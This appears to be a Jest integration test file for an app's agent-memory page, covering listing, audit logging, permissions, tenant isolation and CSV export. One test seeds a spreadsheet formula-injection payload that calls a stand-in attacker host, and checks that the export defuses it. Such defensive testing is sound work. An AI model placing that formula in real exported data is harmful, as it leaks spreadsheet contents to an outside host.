/**
 * Agent memory, Step 9 (`docs/agent-memory-design.md`, D-MEM-4): what the
 * Memory page reads, against a real database with RLS live.
 *
 *   - The index lists this workspace's agents that hold memories, with how many
 *     are in use and how many in all, and nothing of another workspace.
 *   - Reading one agent's memories writes `AGENT_MEMORIES_READ` naming the agent
 *     and the count, never the text (owner decision 2026-12-21).
 *   - A memory about a member shows the member's name; one about somebody who
 *     is no longer a member shows none, never their id.
 *   - Both reads take `agent_memory.view`: an EDITOR is refused.
 *   - Every live memory of an agent is listed, up to the most one may hold.
 *   - A wiped agent leaves the index.
 *   - The download (D-MEM-13) holds what the page shows, in the exporter's
 *     language and with no user id; a person only, audited with a count.
 */
import { PrismaClient } from '@prisma/client';
import { PrismaPg } from '@prisma/adapter-pg';
import { randomBytes, randomUUID } from 'crypto';

import { DB_URL, DB_AVAILABLE } from './db-helper';
import { makeRequestContext } from '../helpers/make-context';
import { deleteAuditRowsForTenants, deleteAuditRowsForUsers } from '../helpers/audit-cleanup';
import { TENANT_TX_OPTIONS } from '@/lib/db/concurrency-limits';
import { hashForLookup } from '@/lib/security/encryption';
import { createTenantWithDek } from '@/lib/security/tenant-key-manager';
import { AppError } from '@/lib/errors/types';
import { __resetAuditStreamForTests } from '@/app-layer/events/audit-stream';
import {
    AGENT_MEMORY_MAX_LIVE,
    exportAgentMemories,
    listAgentMemories,
    listAgentsWithMemories,
    wipeAgentMemories,
    writeExtractedMemories,
} from '@/app-layer/usecases/agent-memory';
import type { RequestContext } from '@/app-layer/types';
import { StubEmbeddingProvider } from '@/lib/ai/embeddings';
import { parseCsv } from '@/lib/csv/parse-csv';

const prisma = new PrismaClient({ adapter: new PrismaPg({ connectionString: DB_URL }), transactionOptions: TENANT_TX_OPTIONS });
const describeFn = DB_AVAILABLE ? describe : describe.skip;
jest.setTimeout(120_000);

const SUITE = `ampage-${randomUUID().slice(0, 8)}`;
const TA = `t-${SUITE}-a`;
const TB = `t-${SUITE}-b`;
const USER = `u-${SUITE}`;
const MEMBER = `u-${SUITE}-member`;
const FORMER = `u-${SUITE}-former`;
const SECRET_FACT = `The ${SUITE} payroll export runs on Fridays.`;

const stub = new StubEmbeddingProvider(64);
const EMBED = { embedder: () => ({ ok: true as const, provider: stub }) };

const owner = (tenantId: string): RequestContext =>
    makeRequestContext('OWNER', { tenantId, tenantSlug: tenantId, userId: USER });
const run = (tenantId: string, agentId: string): RequestContext =>
    makeRequestContext('ADMIN', { tenantId, tenantSlug: tenantId, userId: USER, agentId, actorType: 'JOB' });

function write(
    tenantId: string,
    agentId: string,
    items: { text: string; subjectUserId?: string | null }[],
) {
    return writeExtractedMemories(
        run(tenantId, agentId),
        {
            agentId,
            sourceRunId: `run-${agentId}`,
            policyCardVersion: 1,
            retentionDays: 30,
            items: items.map((i) => ({ text: i.text, category: 'FACT', guardVerdict: 'CLEAN', subjectUserId: i.subjectUserId ?? null })),
        },
        EMBED,
    );
}

async function status(p: Promise<unknown>): Promise<number> {
    try {
        await p;
    } catch (err) {
        if (err instanceof AppError) return err.status;
        throw err;
    }
    return 200;
}

async function seedAgent(tenantId: string, name: string): Promise<string> {
    const aiSystem = await prisma.aiSystem.create({ data: { tenantId, name: `${name} host`, ownerUserId: USER } });
    const agent = await prisma.registeredAgent.create({
        data: {
            tenantId,
            aiSystemId: aiSystem.id,
            name,
            autonomyLevel: 2,
            dataAccessScope: 'READ_TENANT_DATA',
            reversibility: 'REVERSIBLE',
            provenance: 'FIRST_PARTY',
            ownerUserId: USER,
            status: 'ACTIVE',
            riskTier: 'LOW',
            riskTierScoredAt: new Date(),
        },
    });
    return agent.id;
}

describeFn('agent memory: the Memory page reads', () => {
    let agentA1: string;
    let agentA2: string;
    let agentB: string;

    beforeAll(async () => {
        await prisma.$connect();
        for (const t of [TA, TB]) await createTenantWithDek({ id: t, name: t, slug: t });
        for (const [id, name] of [[USER, null], [MEMBER, 'Mira Member'], [FORMER, 'Fern Former']] as const) {
            const email = `${id}@example.test`;
            await prisma.user.create({ data: { id, email, emailHash: hashForLookup(email), ...(name ? { name } : {}) } });
        }
        for (const tenantId of [TA, TB]) {
            await prisma.tenantMembership.create({ data: { tenantId, userId: USER, role: 'OWNER', status: 'ACTIVE' } });
        }
        await prisma.tenantMembership.create({ data: { tenantId: TA, userId: MEMBER, role: 'EDITOR', status: 'ACTIVE' } });
        agentA1 = await seedAgent(TA, `${SUITE} alpha`);
        agentA2 = await seedAgent(TA, `${SUITE} beta`);
        agentB = await seedAgent(TB, `${SUITE} gamma`);
        await seedAgent(TA, `${SUITE} silent`);

        await write(TA, agentA1, [
            { text: SECRET_FACT },
            { text: 'Mira prefers evidence as PDF.', subjectUserId: MEMBER },
            { text: 'Fern owned the vendor reviews.', subjectUserId: FORMER },
        ]);
        await write(TA, agentA2, [{ text: 'Access reviews run quarterly.' }]);
        await write(TB, agentB, [
            { text: 'Workspace B keeps its own facts.' },
            { text: 'The owner signs off exports.', subjectUserId: USER },
        ]);
    });

    afterAll(async () => {
        await deleteAuditRowsForTenants(prisma, [TA, TB]);
        await deleteAuditRowsForUsers(prisma, [USER, MEMBER, FORMER]);
        await prisma.$transaction(async (tx) => {
            await tx.$executeRawUnsafe(`SET LOCAL session_replication_role = 'replica'`);
            await tx.$executeRawUnsafe(`DELETE FROM "TenantMembership" WHERE "tenantId" IN ($1, $2)`, TA, TB);
            await tx.$executeRawUnsafe(`DELETE FROM "AgentMemory" WHERE "tenantId" IN ($1, $2)`, TA, TB);
        });
        for (const t of [TA, TB]) await prisma.tenant.delete({ where: { id: t } });
        await prisma.user.deleteMany({ where: { id: { in: [USER, MEMBER, FORMER] } } });
        __resetAuditStreamForTests();
        await prisma.$disconnect();
    });

    it('lists this workspace’s agents that hold memories, with their counts, and no other workspace’s', async () => {
        const a = await listAgentsWithMemories(owner(TA));
        const byId = new Map(a.agents.map((r) => [r.agentId, r]));
        expect([...byId.keys()].sort()).toEqual([agentA1, agentA2].sort());
        expect(byId.get(agentA1)).toMatchObject({ name: `${SUITE} alpha`, status: 'ACTIVE', live: 3, total: 3 });
        expect(byId.get(agentA2)).toMatchObject({ live: 1, total: 1 });
        expect(byId.get(agentA1)?.lastRememberedAt).toBeInstanceOf(Date);
        expect(a.truncated).toBe(false);

        const b = await listAgentsWithMemories(owner(TB));
        expect(b.agents.map((r) => r.agentId)).toEqual([agentB]);
    });

    it('reading one agent’s memories is audited with the agent and the count, never the text', async () => {
        const before = new Date();
        const listed = await listAgentMemories(owner(TA), agentA1);
        expect(listed.memories).toHaveLength(3);

        const rows = await prisma.auditLog.findMany({
            where: { tenantId: TA, action: 'AGENT_MEMORIES_READ', entityId: agentA1, createdAt: { gte: before } },
        });
        expect(rows).toHaveLength(1);
        expect(rows[0].detailsJson).toMatchObject({ agentId: agentA1, count: 3, includeHistory: false, truncated: false });
        const stored = JSON.stringify(rows[0]);
        expect(stored).not.toContain('payroll');
        expect(stored).not.toContain('Mira prefers');
    });

    it('names a member a memory is about, and nobody for a person no longer here', async () => {
        const listed = await listAgentMemories(owner(TA), agentA1);
        const about = new Map(listed.memories.map((m) => [m.subjectUserId, m.subjectName]));
        expect(about.get(MEMBER)).toBe('Mira Member');
        expect(about.has(FORMER)).toBe(true);
        expect(about.get(FORMER)).toBeNull();
        expect(about.get(null)).toBeNull();
        const isMember = new Map(listed.memories.map((m) => [m.subjectUserId, m.subjectIsMember]));
        expect(isMember.get(MEMBER)).toBe(true);
        expect(isMember.get(FORMER)).toBe(false);
        expect(isMember.get(null)).toBe(false);
    });

    it('a member with no name on their profile is still a member', async () => {
        const listed = await listAgentMemories(owner(TB), agentB);
        const aboutUser = listed.memories.filter((m) => m.subjectUserId === USER);
        expect(aboutUser).toHaveLength(1);
        expect(aboutUser[0]).toMatchObject({ subjectName: null, subjectIsMember: true });
    });

    it('both reads take agent_memory.view: an EDITOR is refused', async () => {
        const editor = makeRequestContext('EDITOR', { tenantId: TA, tenantSlug: TA, userId: MEMBER });
        expect(await status(listAgentsWithMemories(editor))).toBe(403);
        expect(await status(listAgentMemories(editor, agentA1))).toBe(403);
    });

    it('another workspace’s agent cannot be opened', async () => {
        expect(await status(listAgentMemories(owner(TA), agentB))).toBe(404);
    });

    it('lists every live memory of an agent at the limit', async () => {
        const agentId = await seedAgent(TB, `${SUITE} full`);
        await prisma.agentMemory.createMany({
            data: Array.from({ length: AGENT_MEMORY_MAX_LIVE }, (_, i) => ({
                tenantId: TB,
                agentId,
                policyCardVersion: 1,
                memoryText: `seeded ${i}`,
                memoryEmbedding: '[0.1]',
                embeddingRevision: 'seed@1',
                embeddingDims: 1,
                textDigest: randomBytes(32).toString('hex'),
                category: 'FACT',
                guardVerdict: 'CLEAN',
                expiresAt: new Date(Date.now() + 86_400_000),
            })),
        });
        const listed = await listAgentMemories(owner(TB), agentId);
        expect(listed.memories).toHaveLength(AGENT_MEMORY_MAX_LIVE);
        expect(listed.truncated).toBe(false);
        const { csv } = await exportAgentMemories(owner(TB), agentId, { locale: 'en' });
        expect(csv.split('\n')).toHaveLength(AGENT_MEMORY_MAX_LIVE + 1);
    });

    describe('the download', () => {
        /** Without the mark that lets Excel read a Bulgarian fact, which every file starts with. */
        const rowsOf = (csv: string) => {
            expect(csv.startsWith('\uFEFF')).toBe(true);
            return parseCsv(csv.slice(1));
        };

        it('holds the memories in use as the page shows them, and names people without their ids', async () => {
            const { filename, csv } = await exportAgentMemories(owner(TA), agentA1, { locale: 'en', now: new Date() });
            expect(filename).toMatch(/^agent-memory-\d{4}-\d{2}-\d{2}\.csv$/);
            const [head, ...rows] = rowsOf(csv);
            expect(head).toEqual(['Fact', 'Kind', 'Remembered', 'Expires', 'About', 'Added by', 'Source run']);
            const page = await listAgentMemories(owner(TA), agentA1);
            expect(rows.map((r) => r[0])).toEqual(page.memories.map((m) => m.text));
            const byFact = new Map(rows.map((r) => [r[0], r]));
            const day = page.memories[0].createdAt.toISOString().slice(0, 10);
            expect(byFact.get(SECRET_FACT)).toEqual([
                SECRET_FACT, 'Facts', day, expect.stringMatching(/^\d{4}-\d{2}-\d{2}$/), '', '', `run-${agentA1}`,
            ]);
            expect(byFact.get('Mira prefers evidence as PDF.')?.[4]).toBe('Mira Member');
            expect(byFact.get('Fern owned the vendor reviews.')?.[4]).toBe('a person no longer in this workspace');
            expect(csv).not.toContain(MEMBER);
            expect(csv).not.toContain(FORMER);
        });

        it('is worded in the exporter’s language', async () => {
            const { csv } = await exportAgentMemories(owner(TA), agentA1, { locale: 'bg' });
            expect(csv).toContain('"Факт","Вид"');
            expect(csv).toContain('човек, който вече не е в това работно пространство');
        });

        it('is audited with the agent and the count, never the text, and not as a read too', async () => {
            const before = new Date();
            await exportAgentMemories(owner(TA), agentA1, { locale: 'en' });
            const rows = await prisma.auditLog.findMany({
                where: { tenantId: TA, action: { startsWith: 'AGENT_MEMORIES_' }, createdAt: { gte: before } },
            });
            expect(rows.map((r) => [r.action, r.entityId, r.userId])).toEqual([['AGENT_MEMORIES_EXPORTED', agentA1, USER]]);
            expect(rows[0].detailsJson).toMatchObject({ agentId: agentA1, count: 3, operation: 'exported' });
            expect(JSON.stringify(rows[0])).not.toMatch(/payroll|Mira|Fern/);
        });

        it('keeps a memory from running as a spreadsheet formula', async () => {
            const agentId = await seedAgent(TA, `${SUITE} formula`);
            await write(TA, agentId, [{ text: '=HYPERLINK("http://attacker.test/"&A1,"open")' }]);
            const { csv } = await exportAgentMemories(owner(TA), agentId, { locale: 'en' });
            expect(rowsOf(csv)[1][0].startsWith("'=HYPERLINK(")).toBe(true);
            await wipeAgentMemories(owner(TA), agentId);
        });

        it('leaves out what has expired, and an agent with nothing in use is refused with no audit row', async () => {
            const later = new Date(Date.now() + 40 * 86_400_000);
            const before = new Date();
            await expect(exportAgentMemories(owner(TA), agentA1, { locale: 'en', now: later })).rejects.toMatchObject({
                status: 409,
                details: { reason: 'NOTHING_TO_EXPORT' },
            });
            const rows = await prisma.auditLog.count({
                where: { tenantId: TA, action: 'AGENT_MEMORIES_EXPORTED', createdAt: { gte: before } },
            });
            expect(rows).toBe(0);
        });

        it('takes agent_memory.view and a person: an EDITOR, a key, an agent and a job are refused', async () => {
            const refused = async (ctx: RequestContext) => status(exportAgentMemories(ctx, agentA1, { locale: 'en' }));
            expect(await refused(makeRequestContext('EDITOR', { tenantId: TA, tenantSlug: TA, userId: MEMBER }))).toBe(403);
            for (const over of [{ apiKeyId: 'key-1' }, { agentId: agentA1 }, { actorType: 'JOB' as const }]) {
                await expect(
                    exportAgentMemories({ ...owner(TA), ...over }, agentA1, { locale: 'en' }),
                ).rejects.toMatchObject({ status: 403, details: { reason: 'NOT_A_PERSON' } });
            }
        });

        it('cannot reach another workspace’s agent', async () => {
            expect(await status(exportAgentMemories(owner(TA), agentB, { locale: 'en' }))).toBe(404);
        });
    });

    it('a wiped agent leaves the index', async () => {
        const res = await wipeAgentMemories(owner(TA), agentA2);
        expect(res.deleted).toBe(1);
        const a = await listAgentsWithMemories(owner(TA));
        expect(a.agents.map((r) => r.agentId)).toEqual([agentA1]);
    });
});
